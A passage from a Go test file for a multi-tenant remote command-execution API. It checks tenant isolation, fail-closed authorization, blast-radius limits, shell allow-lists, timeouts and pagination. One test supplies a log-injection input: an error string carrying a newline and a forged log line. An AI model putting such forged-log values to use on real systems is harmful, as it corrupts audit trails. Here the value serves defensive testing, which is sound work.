			assert.Equal(t, "BANNED_PATTERN", resp.Error.Code,
				"error code must be BANNED_PATTERN for pattern %q", tc.name)
		})
	}
}

// ---- [REQUIRED TEST] Cross-tenant RBAC (C3) ----------------------------------

// TestRunCommandSingle_RejectsCrossTenantSteward verifies that
// POST /api/v1/runs/command returns HTTP 403 when the principal's tenant is
// not a path-prefix of the target steward's tenant.
func TestRunCommandSingle_RejectsCrossTenantSteward(t *testing.T) {
	t.Parallel()
	// Steward belongs to "msp-a" — not reachable from "test-tenant".
	stewards := []fleet.StewardResult{
		{ID: "steward-cross", TenantID: "msp-a"},
	}
	server, _, _ := setupRunServer(t, stewards)

	// test-tenant principal: cannot access stewards in msp-a.
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	rawContent := []byte("hostname")
	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "id:steward-cross",
		"content": base64.StdEncoding.EncodeToString(rawContent),
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", []string{"steward-cross"})))
	assert.Equal(t, http.StatusForbidden, rec.Code,
		"cross-tenant exec must return 403; body: %s", rec.Body.String())

	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.NotNil(t, resp.Error)
	assert.Equal(t, "FORBIDDEN", resp.Error.Code)
}

// ---- Issue #4091: exec tenant scoping must deny on error, not permit --------

// errorRunFleetQuery is a real FleetQuery implementation whose Search always
// fails, modeling a transient fleet-store outage. Not a mock — it satisfies the
// fleet.FleetQuery interface exactly like staticRunFleetQuery.
type errorRunFleetQuery struct{}

func (errorRunFleetQuery) Search(_ context.Context, _ fleet.Filter) ([]fleet.StewardResult, error) {
	return nil, errors.New("fleet store unavailable")
}

func (q errorRunFleetQuery) Resolve(ctx context.Context, filter fleet.Filter) (fleet.Selection, error) {
	stewards, err := q.Search(ctx, filter)
	return fleet.Selection{Stewards: stewards}, err
}

func (errorRunFleetQuery) Count(_ context.Context, _ fleet.Filter) (int, error) {
	return 0, errors.New("fleet store unavailable")
}

// TestEnforceExecTenantScope_FleetQueryError_DeniesDistinguishablyFromForbidden
// is the [REQUIRED TEST] for AC1: when the fleet query dependency errors,
// enforceExecTenantScope cannot establish whether the target steward is in
// scope, so it must deny — and the HTTP surface (handlePostRunCommand) must
// carry that denial as 503/SERVICE_UNAVAILABLE, not the 403/FORBIDDEN shape used
// for a genuine out-of-scope steward. Collapsing the two into one response would
// pass a fix that just swaps "allow" for "forbidden" on error, which is exactly
// the failure this AC guards against: a transient store outage would then look
// to real users like a permissions problem instead of a service outage.
func TestEnforceExecTenantScope_FleetQueryError_DeniesDistinguishablyFromForbidden(t *testing.T) {
	t.Parallel()
	server, _, _ := setupRunServer(t, nil)
	server.fleetQuery = errorRunFleetQuery{}

	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	rawContent := []byte("hostname")
	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "id:some-steward",
		"content": base64.StdEncoding.EncodeToString(rawContent),
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", []string{"some-steward"})))

	require.Equal(t, http.StatusServiceUnavailable, rec.Code,
		"a fleet-query error must deny, surfaced as 503 (could-not-verify), not silently permit; body: %s", rec.Body.String())

	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	require.NotNil(t, resp.Error)
	assert.Equal(t, "SERVICE_UNAVAILABLE", resp.Error.Code,
		"the error-path denial must be distinguishable from the out-of-scope FORBIDDEN denial "+
			"asserted by TestRunCommandSingle_RejectsCrossTenantSteward — \"could not check\" and "+
			"\"checked and denied\" are different facts")
	assert.NotEqual(t, "FORBIDDEN", resp.Error.Code)
}

// TestEnforceExecTenantScope_NilFleetQuery_Denies is the [REQUIRED TEST] for AC2:
// enforceExecTenantScope must deny, not allow, when its fleetQuery dependency is
// nil. This is called directly (not through the HTTP handler) because the only
// two call sites are inside handlePostRunCommand, which already returns 503 on
// s.fleetQuery == nil before either call is reached — the helper's nil branch is
// unreachable in production today, but that must not make it unsafe: a future
// caller that does not have the same guard would otherwise fail open.
func TestEnforceExecTenantScope_NilFleetQuery_Denies(t *testing.T) {
	server := &Server{} // fleetQuery is nil

	decision := server.enforceExecTenantScope(context.Background(), "some-steward", "test-tenant")

	assert.Equal(t, execScopeIndeterminate, decision,
		"a nil fleetQuery must deny (indeterminate), not allow")
	assert.NotEqual(t, execScopeAllowed, decision)
}

// TestEnforceExecTenantScope_SubtreeDecisionsThroughTenantAncestry is a [REQUIRED
// TEST] for the ParentID-ancestry scope check: with the real fleet query wiring
// of setupRunServer and a real tenant tree (root > msp-a > client-1, root > msp-b),
// a principal scoped to msp-a is allowed on a descendant (client-1) steward and
// forbidden on a sibling-tenant (msp-b) steward.
func TestEnforceExecTenantScope_SubtreeDecisionsThroughTenantAncestry(t *testing.T) {
	server, _, _ := setupRunServer(t, []fleet.StewardResult{
		{ID: "steward-client-1", TenantID: "client-1"},
		{ID: "steward-msp-b", TenantID: "msp-b"},
	})
	seedTenantTree(t, server)
	// staticRunFleetQuery ignores the filter; narrow it to the requested device
	// the way the production fleet query does for fleet.Filter{DeviceID: ...}.
	server.fleetQuery = deviceFilteringRunFleetQuery{inner: server.fleetQuery}

	assert.Equal(t, execScopeAllowed,
		server.enforceExecTenantScope(context.Background(), "steward-client-1", "msp-a"),
		"a client-1 steward is inside msp-a's subtree")
	assert.Equal(t, execScopeForbidden,
		server.enforceExecTenantScope(context.Background(), "steward-msp-b", "msp-a"),
		"an msp-b steward is outside msp-a's subtree")
}

// deviceFilteringRunFleetQuery wraps a fleet query and keeps only the results
// matching Filter.DeviceID when one is set.
type deviceFilteringRunFleetQuery struct{ inner fleet.FleetQuery }

func (q deviceFilteringRunFleetQuery) Search(ctx context.Context, f fleet.Filter) ([]fleet.StewardResult, error) {
	all, err := q.inner.Search(ctx, f)
	if err != nil || f.DeviceID == "" {
		return all, err
	}
	var out []fleet.StewardResult
	for _, r := range all {
		if r.ID == f.DeviceID {
			out = append(out, r)
		}
	}
	return out, nil
}

func (q deviceFilteringRunFleetQuery) Resolve(ctx context.Context, filter fleet.Filter) (fleet.Selection, error) {
	stewards, err := q.Search(ctx, filter)
	return fleet.Selection{Stewards: stewards}, err
}

func (q deviceFilteringRunFleetQuery) Count(ctx context.Context, f fleet.Filter) (int, error) {
	r, err := q.Search(ctx, f)
	return len(r), err
}

// ---- Issue #4091: blast-radius inheritance must take the minimum, not the last --

// TestResolveMaxTargetsForTenant_MinAcrossPath_NotLastWins is the [REQUIRED TEST]
// for AC3, using the pinned three-level shape where the strictest bound is held
// by the ROOT, not the leaf: root=100, middle=5000 (the widening attempt this
// item exists to stop), leaf=2000 (wider than root, narrower than middle).
// Last-wins (the pre-fix behavior) resolves to the leaf's 2000; min-across-path
// (the fix) resolves to the root's 100. A test where the leaf holds the minimum
// would pass both implementations and prove nothing — this shape is required
// specifically because it only agrees with the fixed implementation.
func TestResolveMaxTargetsForTenant_MinAcrossPath_NotLastWins(t *testing.T) {
	server := setupTestServer(t)

	blastStore := newTestBlastRadiusPolicyStore()
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "root", MaxTargets: ptrInt(100),
	}))
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "msp-a", MaxTargets: ptrInt(5000),
	}))
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "client-1", MaxTargets: ptrInt(2000),
	}))
	server.SetBlastRadiusPolicyStore(blastStore)
	server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
		"client-1": {"root", "msp-a", "client-1"},
	}))

	got := server.resolveMaxTargetsForTenant(context.Background(), "client-1")

	assert.Equal(t, 100, got,
		"inheritance must resolve to the root's strictest bound (100), not the leaf's "+
			"wider one (2000) or the middle tenant's widening attempt (5000) — a leaf must "+
			"never be able to raise a bound its ancestor set")
}

// ---- Issue #4099: a mid-walk policy-lookup error must not discard an already- --
// ---- resolved narrower bound in favor of the default --------------------------

// failingBlastRadiusPolicyStore wraps a real testBlastRadiusPolicyStore and returns
// an error from GetPolicy for any tenantID in failOn, modeling a storage hiccup that
// hits only some elements of a multi-tenant path walk — the shape #4099 exists to
// fix. Distinct from errorAssurancePolicyStore (assurance_resolve_test.go), which
// always errors and so cannot express "ancestor succeeded, descendant failed."
type failingBlastRadiusPolicyStore struct {
	*testBlastRadiusPolicyStore
	failOn map[string]bool
}

func newFailingBlastRadiusPolicyStore(failOn ...string) *failingBlastRadiusPolicyStore {
	fail := make(map[string]bool, len(failOn))
	for _, id := range failOn {
		fail[id] = true
	}
	return &failingBlastRadiusPolicyStore{
		testBlastRadiusPolicyStore: newTestBlastRadiusPolicyStore(),
		failOn:                     fail,
	}
}

func (s *failingBlastRadiusPolicyStore) GetPolicy(ctx context.Context, tenantID string) (*business.BlastRadiusPolicy, error) {
	if s.failOn[tenantID] {
		return nil, errors.New("blast-radius policy store unavailable")
	}
	return s.testBlastRadiusPolicyStore.GetPolicy(ctx, tenantID)
}

// TestResolveMaxTargetsForTenant_MidWalkPolicyError_KeepsNarrowerKnownBound is the
// [REQUIRED TEST] for AC1: when an ancestor earlier in the path has already
// supplied a bound narrower than the default, and a later path element's
// GetPolicy call fails, the resolved bound must be the narrower known value, not
// the default. The pre-fix code abandons the walk on any GetPolicy error and
// returns defaultMaxOperatorPayloadTargets (1000) unconditionally, discarding the
// root's already-resolved 50 — this test fails on revert.
func TestResolveMaxTargetsForTenant_MidWalkPolicyError_KeepsNarrowerKnownBound(t *testing.T) {
	server := setupTestServer(t)

	blastStore := newFailingBlastRadiusPolicyStore("msp-a")
	require.NoError(t, blastStore.SetPolicy(context.Background(), &business.BlastRadiusPolicy{
		TenantID: "root", MaxTargets: ptrInt(50),
	}))
	server.SetBlastRadiusPolicyStore(blastStore)
	server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
		"client-1": {"root", "msp-a", "client-1"},
	}))

	got := server.resolveMaxTargetsForTenant(context.Background(), "client-1")

	assert.Equal(t, 50, got,
		"a GetPolicy error at 'msp-a' must not discard the narrower bound (50) "+
			"already resolved from 'root' in favor of the default (1000)")
}

// TestResolveMaxTargetsForTenant_FirstLookupFailure_ResolvesToDefault is the
// [REQUIRED TEST] for AC2: when nothing about the tenant's policy is known yet —
// GetTenantPath itself fails, or the first GetPolicy in the walk fails — there is
// no narrower bound to fall back to, so the resolver returns the default.
func TestResolveMaxTargetsForTenant_FirstLookupFailure_ResolvesToDefault(t *testing.T) {
	t.Run("GetTenantPath error", func(t *testing.T) {
		server := setupTestServer(t)
		server.SetBlastRadiusPolicyStore(newTestBlastRadiusPolicyStore())
		server.SetTenantStore(errorTenantStore{})

		got := server.resolveMaxTargetsForTenant(context.Background(), "client-1")

		assert.Equal(t, defaultMaxOperatorPayloadTargets, got,
			"a GetTenantPath error means nothing is known yet; must resolve to the default")
	})

	t.Run("first GetPolicy in the walk errors", func(t *testing.T) {
		server := setupTestServer(t)
		blastStore := newFailingBlastRadiusPolicyStore("root")
		server.SetBlastRadiusPolicyStore(blastStore)
		server.SetTenantStore(newTestTenantStoreWithPath(map[string][]string{
			"client-1": {"root", "msp-a", "client-1"},
		}))

		got := server.resolveMaxTargetsForTenant(context.Background(), "client-1")

		assert.Equal(t, defaultMaxOperatorPayloadTargets, got,
			"a GetPolicy error on the first path element leaves no narrower bound "+
				"resolved yet; must resolve to the default")
	})
}

// TestPostRunCommand_StorageErrorDuringBlastRadiusResolution_DoesNotFailClosed is
// the [REQUIRED TEST] for AC3: a storage error while resolving the blast-radius
// bound must still permit a dispatch within the resolved bound — treating any
// resolution error as "reject everything" is not an acceptable fallback, per the
// documented rationale resolveMaxTargetsForTenant restates (Issue #4099).
func TestPostRunCommand_StorageErrorDuringBlastRadiusResolution_DoesNotFailClosed(t *testing.T) {
	t.Parallel()
	stewards := []fleet.StewardResult{
		{ID: "err-steward-1", TenantID: "test-tenant"},
		{ID: "err-steward-2", TenantID: "test-tenant"},
	}
	server, _, queue := setupRunServer(t, stewards)

	server.SetBlastRadiusPolicyStore(newTestBlastRadiusPolicyStore())
	server.SetTenantStore(errorTenantStore{}) // GetTenantPath always fails

	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	targets := []string{"err-steward-1", "err-steward-2"}
	rawContent := []byte("echo hi")
	content := base64.StdEncoding.EncodeToString(rawContent)

	rec := postRunCommand(t, server, execPrincipal, withEnvelopeFields(map[string]interface{}{
		"target":  "all",
		"content": content,
		"shell":   "bash",
	}, signedOperatorEnvelopeFields(t, server, execPrincipal.ID, rawContent, "bash", targets)))

	require.Equal(t, http.StatusOK, rec.Code,
		"a blast-radius-resolution storage error must not fail the dispatch closed "+
			"when the request is within the resolved (default) bound; body: %s", rec.Body.String())

	for _, id := range targets {
		assert.NotEmpty(t, queue.PeekForDevice(id),
			"dispatch must reach the execution queue for %s despite the resolution error", id)
	}
}

// ---- Service unavailable when manager not wired -----------------------------

func TestRunEndpoints_ServiceUnavailable_WhenManagerNotWired(t *testing.T) {
	server := setupTestServer(t)
	// steward:execute-scripts requires AssuranceStrong (Issue #3687); POST/DELETE
	// routes present a Strong-assurance principal directly instead of an X-API-Key
	// credential (Machine-assurance, which can no longer reach these gates).
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	readKey := NewTestKey(t, server, []string{"steward:read-scripts"})

	t.Run("POST /api/v1/runs/command", func(t *testing.T) {
		rec := postRunCommand(t, server, execPrincipal, map[string]interface{}{"content": "X", "shell": "bash"})
		assert.Equal(t, http.StatusServiceUnavailable, rec.Code)
	})
	t.Run("GET /api/v1/runs/some-id", func(t *testing.T) {
		rec := getRun(t, server, readKey, "some-id")
		assert.Equal(t, http.StatusServiceUnavailable, rec.Code)
	})
	t.Run("GET /api/v1/runs/some-id/jobs", func(t *testing.T) {
		rec := getRunJobs(t, server, readKey, "some-id")
		assert.Equal(t, http.StatusServiceUnavailable, rec.Code)
	})
	t.Run("DELETE /api/v1/runs/some-id", func(t *testing.T) {
		rec := deleteRun(t, server, execPrincipal, "some-id")
		assert.Equal(t, http.StatusServiceUnavailable, rec.Code)
	})
}

// TestAllowedShellsMatchesExecutorTaxonomy pins the controller allow-list to the
// steward executor's accepted shells so the two never drift (Issue #1995, root
// cause B). The unified taxonomy is: bash/sh (Unix), powershell/pwsh/cmd (Windows),
// with pwsh also valid on Unix.
func TestAllowedShellsMatchesExecutorTaxonomy(t *testing.T) {
	want := map[string]bool{
		string(scriptmodule.ShellBash):       true,
		string(scriptmodule.ShellSh):         true,
		string(scriptmodule.ShellPowerShell): true,
		string(scriptmodule.ShellPwsh):       true,
		string(scriptmodule.ShellCmd):        true,
	}

	assert.Equal(t, want, allowedShells,
		"controller allow-list must match the executor shell taxonomy")

	// Specifically guard the two shells regressed in Issue #1995.
	assert.True(t, allowedShells["powershell"], "Windows PowerShell 5.1 must be dispatchable")
	assert.True(t, allowedShells["pwsh"], "PowerShell Core must be dispatchable")
}

// ── handleListRuns tests ──────────────────────────────────────────────────────

// listRunsAs sends GET /api/v1/runs with the given principal and optional query string.
func listRunsAs(server *Server, principal *Principal, query string) *httptest.ResponseRecorder {
	url := "/api/v1/runs"
	if query != "" {
		url += "?" + query
	}
	req := httptest.NewRequest(http.MethodGet, url, nil)
	req = withPrincipal(req, principal)
	rec := httptest.NewRecorder()
	server.handleListRuns(rec, req)
	return rec
}

// TestHandleListRuns_NilManager_Returns503 verifies the service-unavailable guard.
func TestHandleListRuns_NilManager_Returns503(t *testing.T) {
	server := setupTestServer(t)
	// runManager is nil by default in setupTestServer.
	rec := listRunsAs(server, adminRunPrincipal(), "")
	require.Equal(t, http.StatusServiceUnavailable, rec.Code)

	var resp ErrorResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	assert.Equal(t, "SERVICE_UNAVAILABLE", resp.Error.Code)
}

// adminRunPrincipal returns a global-admin principal for run handler tests.
func adminRunPrincipal() *Principal {
	return &Principal{ID: "cfgms-admin", Assurance: session.AssuranceBasic, GlobalScope: true, TenantID: ""}
}

// signingAdminPrincipal is the admin-shaped principal for tests that sign an operator payload.
// It is account-bound (its ID is the account the certificate is bound to): the bootstrap mTLS
// admin has no account, and an accountless principal cannot sign an operator payload.
func signingAdminPrincipal() *Principal {
	return &Principal{ID: "cfgms-admin", Assurance: session.AssuranceBasic, TenantID: "", AccountBound: true}
}

// failingListRunStore is a real RunStore test implementation (not a mock of a
// CFGMS component) whose ListRuns always fails with a configured error. All
// other RunStore methods come from the embedded real store.
type failingListRunStore struct {
	controllerrun.RunStore
	err error
}

func (s *failingListRunStore) ListRuns(string, int, int) ([]*controllerrun.RunRecord, error) {
	return nil, s.err
}

// TestHandleListRuns_StoreError_LogIsSanitized verifies that a run-store error whose
// text carries a newline is logged without a raw newline (go/log-injection).
func TestHandleListRuns_StoreError_LogIsSanitized(t *testing.T) {
	logger := &errorCapturingLogger{}
	server := setupTestServerWithLogger(t, logger)
	server.SetRunManager(controllerrun.NewManager(&failingListRunStore{
		err: errors.New("store failure\nINJECTED forged log line"),
	}, nil), newTestRunQueue(t))

	rec := listRunsAs(server, adminRunPrincipal(), "")
	require.Equal(t, http.StatusInternalServerError, rec.Code)

	logged, ok := logger.kvValue("error").(string)
	require.True(t, ok, "error log value must be a sanitized string, got %T", logger.kvValue("error"))
	assert.NotContains(t, logged, "\n")
	assert.NotContains(t, logged, "\r")
	assert.Contains(t, logged, "INJECTED")
}

// TestHandleListRuns_NoPrincipal_Returns401 verifies the auth guard.
func TestHandleListRuns_NoPrincipal_Returns401(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)

	req := httptest.NewRequest(http.MethodGet, "/api/v1/runs", nil)
	rec := httptest.NewRecorder()
	server.handleListRuns(rec, req)
	require.Equal(t, http.StatusUnauthorized, rec.Code)
}

// TestHandleListRuns_EmptyList_NeverNull verifies that an empty store returns [] not null.
func TestHandleListRuns_EmptyList_NeverNull(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)

	rec := listRunsAs(server, adminRunPrincipal(), "")
	require.Equal(t, http.StatusOK, rec.Code)

	var raw map[string]json.RawMessage
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &raw))
	assert.Equal(t, json.RawMessage("[]"), raw["data"], "empty run list must serialize as [] not null")
}

// TestHandleListRuns_CrossTenantIsolation is the [REQUIRED TEST] verifying that a
// principal in tenant A cannot see tenant B's runs.
func TestHandleListRuns_CrossTenantIsolation(t *testing.T) {
	t.Parallel()
	stewards := []fleet.StewardResult{{ID: "s-1", TenantID: "tenant-a"}}
	server, _, _ := setupRunServer(t, stewards)

	principalA := &Principal{ID: "user-a", TenantID: "tenant-a", Assurance: session.AssuranceMachine}
	principalB := &Principal{ID: "user-b", TenantID: "tenant-b", Assurance: session.AssuranceMachine}

	storeRunScript(t, server, "tenant-a", "script-a", "1.0.0", "echo a\n")
	storeRunScript(t, server, "tenant-b", "script-b", "1.0.0", "echo b\n")

	// Create a run under tenant-a and one under tenant-b.
	startStepRun(t, server, "tenant-a", principalA.ID, "script-a")
	startStepRun(t, server, "tenant-b", principalB.ID, "script-b")

	// List as tenant-a: must see exactly 1 run belonging to tenant-a.
	recList := listRunsAs(server, principalA, "")
	require.Equal(t, http.StatusOK, recList.Code)

	var resp APIResponse
	require.NoError(t, json.Unmarshal(recList.Body.Bytes(), &resp))
	runs, ok := resp.Data.([]interface{})
	require.True(t, ok, "data must be an array")
	require.Len(t, runs, 1, "tenant-a must see exactly 1 run, not tenant-b's")

	runMap, ok := runs[0].(map[string]interface{})
	require.True(t, ok)
	assert.Equal(t, "tenant-a", runMap["tenant_id"], "the visible run must belong to tenant-a")

	// List as tenant-b: must see exactly 1 run belonging to tenant-b.
	recListB := listRunsAs(server, principalB, "")
	require.Equal(t, http.StatusOK, recListB.Code)

	var respB APIResponse
	require.NoError(t, json.Unmarshal(recListB.Body.Bytes(), &respB))
	runsB, ok := respB.Data.([]interface{})
	require.True(t, ok, "data must be an array")
	require.Len(t, runsB, 1, "tenant-b must see exactly 1 run, not tenant-a's")

	runMapB, ok := runsB[0].(map[string]interface{})
	require.True(t, ok)
	assert.Equal(t, "tenant-b", runMapB["tenant_id"])
}

// [REQUIRED TEST] TestHandleListRuns_PaginationClamping verifies that limit/offset
// clamping mirrors the convention in handlers_audit.go.
func TestHandleListRuns_PaginationClamping(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)
	p := adminRunPrincipal()

	// limit > 500 is silently clamped; request must succeed.
	rec := listRunsAs(server, p, "limit=9999")
	assert.Equal(t, http.StatusOK, rec.Code, "limit=9999 must be clamped to 500, not error")

	// limit=0 is clamped to 1; request must succeed.
	rec = listRunsAs(server, p, "limit=0")
	assert.Equal(t, http.StatusOK, rec.Code, "limit=0 must be clamped to 1, not error")

	// Non-numeric params are silently ignored; defaults apply.
	rec = listRunsAs(server, p, "limit=notanumber&offset=bad")
	assert.Equal(t, http.StatusOK, rec.Code, "invalid params must be silently ignored")

	// Valid offset with no data returns empty list.
	rec = listRunsAs(server, p, "offset=100&limit=10")
	assert.Equal(t, http.StatusOK, rec.Code)
}

// TestHandleListRuns_PaginationOffsetLimit verifies that offset and limit correctly
// slice the result set.
func TestHandleListRuns_PaginationOffsetLimit(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "s-1", TenantID: "tenant-pg"}}
	server, _, _ := setupRunServer(t, stewards)
	p := &Principal{ID: "user-pg", TenantID: "tenant-pg", Assurance: session.AssuranceMachine}

	storeRunScript(t, server, "tenant-pg", "script-pg", "1.0.0", "echo pg\n")

	// Create 3 runs.
	for i := 0; i < 3; i++ {
		startStepRun(t, server, "tenant-pg", p.ID, "script-pg")
	}

	// Fetch all 3 with a generous limit.
	rec := listRunsAs(server, p, "limit=10")
	require.Equal(t, http.StatusOK, rec.Code)
	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	all, ok := resp.Data.([]interface{})
	require.True(t, ok)
	require.Len(t, all, 3, "limit=10 must return all 3 runs")

	// Fetch with limit=2: should return exactly 2.
	rec = listRunsAs(server, p, "limit=2")
	require.Equal(t, http.StatusOK, rec.Code)
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	page1, ok := resp.Data.([]interface{})
	require.True(t, ok)
	assert.Len(t, page1, 2, "limit=2 must return exactly 2 runs")

	// Fetch with offset=2 and limit=10: should return exactly 1.
	rec = listRunsAs(server, p, "limit=10&offset=2")
	require.Equal(t, http.StatusOK, rec.Code)
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	page2, ok := resp.Data.([]interface{})
	require.True(t, ok)
	assert.Len(t, page2, 1, "offset=2 must return the remaining 1 run")
}

// fixedStewardProvider feeds the real fleet.MemoryQuery a fixed steward list, so
// run targets resolve through the production filter logic (IDs, selectors,
// tenant scope).
type fixedStewardProvider []fleet.StewardData

func (p fixedStewardProvider) GetAllStewards() []fleet.StewardData { return p }

// countingFleetQuery counts searches against a real FleetQuery, so a test can
// prove the run's targets are resolved once — the authorized list is the
// dispatched list (Issue #4554).
type countingFleetQuery struct {
	fleet.FleetQuery
	searches atomic.Int32
}

func (q *countingFleetQuery) Search(ctx context.Context, f fleet.Filter) ([]fleet.StewardResult, error) {
	q.searches.Add(1)
	return q.FleetQuery.Search(ctx, f)
}

func (q *countingFleetQuery) Resolve(ctx context.Context, filter fleet.Filter) (fleet.Selection, error) {
	stewards, err := q.Search(ctx, filter)
	return fleet.Selection{Stewards: stewards}, err
}

// setupCrossingRunServer is a run server over the real fleet.MemoryQuery with a
// tenant-crossing store and a client tenant ("msp-run", beneath the seeded root)
// for ADR-025 boundary tests.
func setupCrossingRunServer(t *testing.T, stewards []fleet.StewardData) (*Server, *controllerrun.Manager, *countingFleetQuery) {
	t.Helper()
	server, manager, _ := setupRunServer(t, nil)
	counting := &countingFleetQuery{FleetQuery: fleet.NewMemoryQuery(fixedStewardProvider(stewards))}
	server.fleetQuery = counting
	wireCrossingStore(t, server)
	_, err := server.tenantManager.CreateTenant(context.Background(), &tenant.TenantRequest{ID: "msp-run", ParentID: testRootTenantID})
	require.NoError(t, err)
	return server, manager, counting
}

// assertNoRunCreated proves a refused run left nothing behind.
func assertNoRunCreated(t *testing.T, manager *controllerrun.Manager) {
	t.Helper()
	runs, err := manager.ListRuns(context.Background(), "", 100, 0)
	require.NoError(t, err)
	assert.Empty(t, runs, "a refused run must create no run record or jobs")
}

func grantRunCrossing(t *testing.T, server *Server, principalID, tenantID string) {
	t.Helper()
	now := time.Now()
	require.NoError(t, server.tenantCrossingStore.CreateTenantCrossing(context.Background(), &business.TenantCrossing{
		ID: "grant-" + principalID, TenantID: tenantID,
		Kind: business.TenantCrossingKindGrant, GrantedBy: "msp-admin",
		CreatedAt: now, ExpiresAt: now.Add(time.Hour),
	}))
}

func signedCommandBody(t *testing.T, server *Server, principalID, target string, targets []string) map[string]interface{} {
	t.Helper()
	return withEnvelopeFields(map[string]interface{}{
		"target":  target,
		"content": base64.StdEncoding.EncodeToString([]byte("hostname")),
		"shell":   "pwsh",
	}, signedOperatorEnvelopeFields(t, server, principalID, []byte("hostname"), "pwsh", targets))
}

// boundRootScopedPrincipal is rootScopedPrincipal resolved from an account (as a session or a
// bound certificate would be), so it can sign an operator payload. Its GlobalScope is true, so
// it stays subject to the ADR-025 boundary exactly as the unbound form is.
func boundRootScopedPrincipal(id string) *Principal {
	p := rootScopedPrincipal(id)
	p.AccountBound = true
	return p
}

var (
	runStewardRoot = fleet.StewardData{ID: "steward-root", TenantID: testRootTenantID}
	runStewardMSP  = fleet.StewardData{ID: "steward-msp", TenantID: "msp-run"}
)

// TestRunCommand_RootScopedWithoutCrossing_Challenged guards the ADR-025 boundary on
// ad-hoc runs: a root-scoped principal dispatching to a steward in a client tenant
// without an active crossing gets the crossing challenge, exactly as config push
// does, and no run is created.
func TestRunCommand_RootScopedWithoutCrossing_Challenged(t *testing.T) {
	t.Parallel()
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{runStewardMSP})
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		boundRootScopedPrincipal("root-operator-run"), signedCommandBody(t, server, "root-operator-run", "id:steward-msp", []string{"steward-msp"}))

	require.Equal(t, http.StatusUnauthorized, rec.Code, rec.Body.String())
	assert.Contains(t, rec.Header().Get("WWW-Authenticate"), `required="tenant-crossing"`)
	assertNoRunCreated(t, manager)
}

// TestRunCommand_RootScopedSelector_Challenged: a fleet selector for /runs/command
// reaching an uncrossed client tenant is refused whole.
func TestRunCommand_RootScopedSelector_Challenged(t *testing.T) {
	t.Parallel()
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{runStewardRoot, runStewardMSP})
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		boundRootScopedPrincipal("root-operator-run"), signedCommandBody(t, server, "root-operator-run", "all", []string{"steward-root", "steward-msp"}))

	require.Equal(t, http.StatusUnauthorized, rec.Code, rec.Body.String())
	assertNoRunCreated(t, manager)
}

// TestRunCommand_RootScopedWithCrossing_Allowed: with an active crossing on the
// steward's tenant the run is dispatched to exactly the authorized steward, and the
// targets are resolved once.
func TestRunCommand_RootScopedWithCrossing_Allowed(t *testing.T) {
	t.Parallel()
	server, manager, counting := setupCrossingRunServer(t, []fleet.StewardData{runStewardMSP})
	caller := boundRootScopedPrincipal("root-operator-run")
	grantRunCrossing(t, server, caller.ID, "msp-run")

	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		caller, signedCommandBody(t, server, caller.ID, "id:steward-msp", []string{"steward-msp"}))

	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	assert.Equal(t, int32(1), counting.searches.Load(), "the authorized target list is the dispatched list: one fleet search")
	runs, err := manager.ListRuns(context.Background(), "", 100, 0)
	require.NoError(t, err)
	require.Len(t, runs, 1)
	jobs, err := manager.ListRunJobs(context.Background(), runs[0].RunID)
	require.NoError(t, err)
	require.Len(t, jobs, 1)
	assert.Equal(t, "steward-msp", jobs[0].DeviceID)
}

// TestPostRunCommand_Timeout covers the per-run execution timeout (Issue #5393): a
// value outside 1s-60m is a 400 stating the range, an in-range value reaches
// QueuedExecution.Timeout, and an absent value gets the 5m default.
func TestPostRunCommand_Timeout(t *testing.T) {
	t.Parallel()
	const content = "hostname"
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "test-tenant"}}
	principal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	post := func(t *testing.T, timeout interface{}) (*httptest.ResponseRecorder, *scriptmodule.ExecutionQueue) {
		server, _, queue := setupRunServer(t, stewards)
		body := withEnvelopeFields(map[string]interface{}{
			"target":  "id:steward-1",
			"content": base64.StdEncoding.EncodeToString([]byte(content)),
			"shell":   "bash",
		}, signedOperatorEnvelopeFields(t, server, principal.ID, []byte(content), "bash", []string{"steward-1"}))
		if timeout != nil {
			body["timeout_seconds"] = timeout
		}
		return postRunCommand(t, server, principal, body), queue
	}

	for _, secs := range []int{0, -5, 3601, 86400} {
		rec, queue := post(t, secs)
		require.Equal(t, http.StatusBadRequest, rec.Code, "timeout_seconds=%d body: %s", secs, rec.Body.String())
		assert.Contains(t, rec.Body.String(), "between 1s and 60m")
		assert.Empty(t, queue.PeekForDevice("steward-1"), "rejected timeout must not queue")
